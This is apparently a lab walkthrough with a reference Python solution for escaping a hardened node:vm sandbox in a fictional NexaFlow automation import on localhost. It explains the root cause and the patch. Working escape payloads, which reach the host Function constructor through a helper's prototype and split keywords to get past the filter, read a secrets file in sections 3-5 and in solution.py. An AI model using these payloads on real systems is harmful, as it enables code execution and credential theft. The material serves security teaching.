# Walkthrough: Automation import (REST-VH-04)

**Engine:** `node:vm` in a hardened context, Node.js 22.23 (worker `api-vh-automation`) · **Account:**
`priya.raman` · **API:** REST v2, `http://127.0.0.1:8580/api/v2`

## 1. The export file

Sign in as `priya.raman` and copy the key from **My account → API access**. The v2 document describes the import:

```bash
export KEY=<your key from /account>
curl -s http://127.0.0.1:8580/api/openapi.json | jq -r '.paths["/automations/import"].post.description'
```

```
Imports an automation exported from another NexaFlow workspace. The export file is a JSON document whose bundle is the automation (name, event and steps) as base64-encoded JSON. Steps are set, tag and notify; exports from older workspaces can also contain script steps. Imported automations are not switched on: try one with a dry run.
```

Two shell helpers: `imp` builds an export file around an automation and imports it, `run` dry-runs an import.

```bash
imp() { B=$(printf '%s' "$1" | base64 -w0); curl -s http://127.0.0.1:8580/api/v2/automations/import -H "X-API-Key: $KEY" \
          -H "Content-Type: application/json" -d "{\"format\":\"nexaflow.automation-export\",\"version\":2,\"bundle\":\"$B\"}"; }
run() { curl -s http://127.0.0.1:8580/api/v2/automations/$1/dry-run -H "X-API-Key: $KEY" -H "Content-Type: application/json" -d '{}'; }
imp '{"name":"Close paid invoices","event":"invoice.paid","steps":[{"type":"set","field":"collection_status","value":"closed"},{"type":"tag","tag":"paid-in-full"}]}'
# {"dry_run":"/api/v2/automations/imp_32cce5a0/dry-run","event":"invoice.paid","id":"imp_32cce5a0","name":"Close paid invoices","status":"imported","steps":2}
run imp_32cce5a0 | jq -c '{steps, actions}'
# {"steps":[{"status":"ok","step":1,"type":"set"},{"status":"ok","step":2,"type":"tag"}],"actions":[{"field":"collection_status","type":"set","value":"closed"},{"tag":"paid-in-full","type":"tag"}]}
```

## 2. A script step

A third helper imports one script step and prints its result or its error:

```bash
s() { R=$(imp "{\"name\":\"VAT check\",\"event\":\"invoice.paid\",\"steps\":[{\"type\":\"script\",\"source\":$(jq -Rn --arg s "$1" '$s')}]}")
      run $(echo "$R" | jq -r .id) | jq -c 'if .error then .error.message else {steps, log} end'; }
s "log('VAT for', data.invoice_number); helpers.round(data.amount * 0.2, 2)"
# {"steps":[{"result":250.38,"status":"ok","step":1,"type":"script"}],"log":["VAT for INV-2026-0173"]}
```

The step is JavaScript, its last value is the result, and `data`, `helpers` and `log` are in scope.

## 3. The hardening

```bash
s "process.version"
# "Step 1: scripts may not use 'process'."
s "this['con'+'structor']['con'+'structor']('return 1')()"
# "Step 1: script error: Code generation from strings disallowed for this context"
s "[helpers['con'+'structor'], helpers.round['con'+'structor'], helpers.round.__proto__]"
# {"steps":[{"result":[null,null,null],"status":"ok","step":1,"type":"script"}],"log":[]}
```

Three layers: a keyword filter after NFKC (`constructor`, `process`, `require`, `import`, `eval`, `Function`); a
context with code generation from strings switched off, so the context's own `Function` cannot compile; and helpers
that answer `constructor`, `prototype` and `__proto__` with nothing.

## 4. The helpers' realm

The helpers were created by the automation service, outside the context. A property lookup is hidden, but the
prototype itself is not:

```bash
s "Object.getPrototypeOf(helpers.round) === Object.getPrototypeOf(function () {})"
# {"steps":[{"result":false,"status":"ok","step":1,"type":"script"}],"log":[]}
s "Object.getPrototypeOf(helpers.round)['con'+'structor']('return 6*7')()"
# {"steps":[{"result":42,"status":"ok","step":1,"type":"script"}],"log":[]}
```

`helpers.round`'s prototype is not the context's `Function.prototype`: it is the host's, the wrapper (a `Proxy` with
only a `get` trap) forwards `getPrototypeOf`, and the host's `Function` compiles code in the host realm, where code
generation is allowed.

## 5. Read the node token

```bash
s "Object.getPrototypeOf(helpers.round)['con'+'structor']('return pro'+'cess')().mainModule['re'+'quire']('fs').readFileSync('/srv/worker/secrets/node-token','utf8')"
```

```
{"steps":[{"result":"1767bcc04c4155c0d3148ee9e8d41b51\n","status":"ok","step":1,"type":"script"}],"log":[]}
```

The step's result is the 32-hex node token of the automation service, and the lab page reports *The rendering
node's private token was read and returned by automation_bundle.dry_run*.

## 6. Why it works

`automation_import()` decodes and checks the export file and hands the steps to `api-vh-automation`, which stores
them. `hardenedScript()` runs a script step with `vm.runInContext()` in a null-prototype context without code
generation, but it binds host functions into that context. `node:vm` is not a security boundary: anything from the
host leads back to the host realm, and hiding a few property names does not hide a prototype. The keyword filter
only blocks spellings.

## 7. The fix

On the patched build the import itself refuses the step:

```
{"error":{"code":"invalid_automation","message":"Step 1: script steps are not supported. Use set, tag or notify steps."}}
```

`secureImport()` and `secureDryRun()` keep automations declarative (set, tag, notify): no JavaScript from an export
file is stored or run. The import and dry run of step 1 work as before.

## 8. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as priya.raman; API key nfk_f66c…
[1] imported imp_dd22ff6b; dry run actions: [{'field': 'collection_status', 'type': 'set', 'value': 'closed'}, {'tag': 'paid-in-full', 'type': 'tag'}]
[2] script step result: 250.38
[3] process.version
      -> Step 1: scripts may not use 'process'.
[3] this['con'+'structor']['con'+'structor']('return 1')()
      -> Step 1: script error: Code generation from strings disallowed for this context
[3] [helpers['con'+'structor'], helpers.round['con'+'structor']]
      -> [null, null]
[3] Object.getPrototypeOf(helpers.round) === Object.getPrototypeOf(function () {})
      -> false
[4] script step result: 938844a9addc2dc776410e2ce2f4c3f9
OBJECTIVE: node token of api-vh-automation: 938844a9addc2dc776410e2ce2f4c3f9
```

On the patched build it stops with `BLOCKED at step 2: script steps are refused (…)` and exits with status 1.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""REST-VH-04 Automation import: a hardened sandbox and a host-realm helper. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

An automation is imported as an export file (JSON whose bundle is the automation, base64-encoded) and played
with a dry run. Script steps, which exports from older workspaces may contain, run in a hardened node:vm context:
no prototype, no code generation from strings, a keyword filter after NFKC, and helpers wrapped in a Proxy that
hides their constructor. The helpers are still functions of the host realm and the Proxy forwards
getPrototypeOf, so Object.getPrototypeOf(helpers.round) is the host's Function.prototype, whose constructor is
the host's Function. Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was
blocked (the patched build stops at step 2).
"""
from __future__ import annotations

import argparse
import base64
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TOKEN_FILE = "/srv/worker/secrets/node-token"
# 'constructor', 'process' and 'require' are split so that the keyword filter never sees them.
READ_TOKEN = ("Object.getPrototypeOf(helpers.round)['con'+'structor']('return pro'+'cess')()"
              f".mainModule['re'+'quire']('fs').readFileSync('{TOKEN_FILE}','utf8')")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def export_file(name: str, steps: list[dict]) -> dict:
    """An automation export as another workspace writes it: the automation is the base64 bundle."""
    automation = {"name": name, "event": "invoice.paid", "steps": steps}
    return {"format": "nexaflow.automation-export", "version": 2,
            "bundle": base64.b64encode(json.dumps(automation).encode()).decode()}


def import_and_run(nf: NexaFlow, name: str, steps: list[dict]) -> tuple[Response, Response | None]:
    imported = nf.api("POST", "/api/v2/automations/import", export_file(name, steps))
    if imported.status != 201:
        return imported, None
    return imported, nf.api("POST", f"/api/v2/automations/{imported.json()['id']}/dry-run", {})


def script(nf: NexaFlow, source: str):
    """Run one script step; returns (result, error)."""
    imported, run = import_and_run(nf, "VAT check", [{"type": "script", "source": source}])
    if run is None:
        return None, imported.json()["error"]["message"]
    if run.status != 200:
        return None, run.json()["error"]["message"]
    return run.json()["steps"][0]["result"], None


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. An ordinary export file: declarative steps only.
    imported, run = import_and_run(nf, "Paid invoices", [{"type": "set", "field": "collection_status",
                                                          "value": "closed"}, {"type": "tag", "tag": "paid-in-full"}])
    if run is None or run.status != 200:
        raise Blocked(f"step 1: the import or dry run failed ({imported.status}: {imported.text[:200]})")
    print(f"[1] imported {imported.json()['id']}; dry run actions: {run.json()['actions']}")

    # 2. A script step, as exports from older workspaces have them.
    value, error = script(nf, "log('VAT for', data.invoice_number); helpers.round(data.amount * 0.2, 2)")
    if error:
        raise Blocked(f"step 2: script steps are refused ({error})")
    print(f"[2] script step result: {value}")

    # 3. What the hardening does.
    for probe in ("process.version", "this['con'+'structor']['con'+'structor']('return 1')()",
                  "[helpers['con'+'structor'], helpers.round['con'+'structor']]",
                  "Object.getPrototypeOf(helpers.round) === Object.getPrototypeOf(function () {})"):
        value, error = script(nf, probe)
        print(f"[3] {probe}\n      -> {error or json.dumps(value)}")

    # 4. The helper's prototype is the host realm's Function.prototype: its constructor compiles in the host.
    value, error = script(nf, READ_TOKEN)
    if error or not isinstance(value, str) or not re.fullmatch(r"[0-9a-f]{32}", value.strip()):
        raise Blocked(f"step 4: the file was not read ({error or value})")
    print(f"[4] script step result: {value.strip()}")
    return value.strip()


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-vh-automation: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
